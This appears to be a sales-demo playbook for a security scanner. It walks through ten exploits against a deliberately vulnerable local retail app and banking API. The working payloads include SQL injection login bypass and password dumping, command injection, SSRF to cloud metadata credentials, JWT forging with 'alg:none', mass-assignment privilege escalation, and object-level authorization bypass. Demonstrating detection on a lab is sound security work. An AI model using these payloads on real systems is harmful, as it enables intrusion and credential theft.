# Demo playbook

Each card has: the setup line for the prospect, the exploit (live, copy-paste), the business
impact, and what to show in the scanner. Keep the "show in scanner" step honest: only demo a
detection that is marked **Detected** in `VULNERABILITIES.md`.

Before any demo: `docker compose up -d --build && python3 scripts/verify.py` (expect all PASS).
Reset state between demos: `docker compose restart` (data is in-memory / tmp).

---

## Card 1: SQL injection to admin takeover (W03, W01)

**Say:** "This is a typical retail login. One quote character decides whether the attacker gets in."

**Do:**
1. Browser: http://127.0.0.1:8080/login, username `admin'--`, any password. You're admin.
2. Dump every password: http://127.0.0.1:8080/search?q=' UNION SELECT id,username,password,email FROM users--

**Impact:** full account takeover and a credential dump with zero valid credentials. Plaintext passwords turn one breach into credential stuffing everywhere else.

**Show in scanner:** DAST finding on `/login` and `/search` with the payload as evidence; SAST finding pointing at the string-built query in `web/app.py`; WAF log entry blocking the same payload once the WAF is in front. The story is the same bug found in code, confirmed live, and blocked at runtime.

---

## Card 2: IDOR, reading other customers' orders (W05)

**Say:** "Logged in as an ordinary customer. Watch the number in the URL."

**Do:** log in as `alice / alice123`, open http://127.0.0.1:8080/orders/1001, then change it to `1002` and `1003`.

**Impact:** any customer can read every other customer's name, email, address and card digits. A reportable privacy breach, and scanners that don't log in will never see it.

**Show in scanner:** authenticated DAST finding (requires a configured login). If the scanner misses it, that is a useful internal finding, not a demo.

---

## Card 3: SSRF to cloud secrets (W06 + W12, C04)

**Say:** "Product image import: give it a URL, it fetches the picture. What if the URL points inward?"

**Do:**
```
http://127.0.0.1:8080/tools/fetch-image?url=http://web:8080/debug/env
```
The response contains the app's environment and secret key. On a real EC2 instance with IMDSv1 (see `iac/terraform/main.tf`), the same request to `http://169.254.169.254/latest/meta-data/iam/security-credentials/` returns live AWS keys for a role with `Action:*`.

**Impact:** a web form becomes full cloud account compromise.

**Show in scanner:** DAST SSRF finding, plus Cloud Security findings for IMDSv1 and the wildcard IAM policy. If the graph view links them, this is the strongest "they find, we connect" moment.

---

## Card 4: Command injection (W07)

**Do:** http://127.0.0.1:8080/tools/ping?host=localhost;id

**Impact:** remote code execution on the server as root (the container runs as root).

**Show in scanner:** DAST + SAST (`shell=True` with user input) + WAF block.

---

## Card 5: Customer becomes admin on the API (A03 + A05)

**Say:** "A mobile banking API. The spec says users can change their name and phone."

```bash
TOKEN=$(curl -s -XPOST localhost:8081/api/v1/auth/login -H 'content-type: application/json' \
  -d '{"email":"bob@lumen.test","password":"bob123"}' | python3 -c 'import sys,json;print(json.load(sys.stdin)["token"])')

# Profile leaks password and SSN
curl -s localhost:8081/api/v1/users/me -H "Authorization: Bearer $TOKEN"

# Mass assignment: promote yourself
curl -s -XPATCH localhost:8081/api/v1/users/me -H "Authorization: Bearer $TOKEN" \
  -H 'content-type: application/json' -d '{"role":"admin"}'

# Admin-only endpoint never checked the role anyway
curl -s localhost:8081/api/v1/admin/users -H "Authorization: Bearer $TOKEN"
```

**Impact:** any customer reads all users' PII and can delete accounts.

**Show in scanner:** API Security findings for excessive data exposure, mass assignment and BFLA against the OpenAPI spec.

---

## Card 6: BOLA, reading someone else's bank account (A01)

```bash
curl -s localhost:8081/api/v1/accounts/503 -H "Authorization: Bearer $TOKEN"
```
Bob reads the admin's account (balance 1,500,000). The #1 API risk in OWASP's list.

---

## Card 7: Forging a token with no key (A02)

```bash
H=$(printf '{"alg":"none","typ":"JWT"}' | base64 | tr -d '=' | tr '/+' '_-')
P=$(printf '{"sub":1,"role":"admin"}' | base64 | tr -d '=' | tr '/+' '_-')
curl -s localhost:8081/api/v1/users/me -H "Authorization: Bearer $H.$P."
```
**Impact:** authentication is optional. The signing secret is also `secret123`, crackable in seconds with hashcat.

---

## Card 8: The API nobody documented (A09)

```bash
curl -s localhost:8081/api/v0/users
```
Not in `openapi.yaml`, no auth, returns every user with passwords. Spec-only testing will never find it.

**Show in scanner:** whether API discovery (from traffic or crawling) surfaces `/api/v0` as undocumented. Validate first.

---

## Card 9: Trusting a partner too much (A10)

```bash
curl -s -XPOST localhost:8081/api/v1/fx/convert -H "Authorization: Bearer $TOKEN" \
  -H 'content-type: application/json' \
  -d '{"amount":10,"rate_source":"http://partner:9000/compromised-rate"}'
```
The API `eval`s the partner's response. A compromised supplier gets code execution in your API; the output comes back in the error message.

**Show in scanner:** SAST finding on `eval` of external input.

---

## Card 10: Secrets and cloud config in the repo (S01-S06, C01-C08, K01-K08)

No exploit needed. Open the repo in the scanner's SAST/Secrets and Cloud Security views and walk through: AWS keys in `config.py`, a private key in `web/deploy/`, a public S3 bucket, a security group open to the world, a privileged pod with the host filesystem mounted.

**Talk track:** "Every one of these takes a single commit to introduce and is invisible to runtime testing."
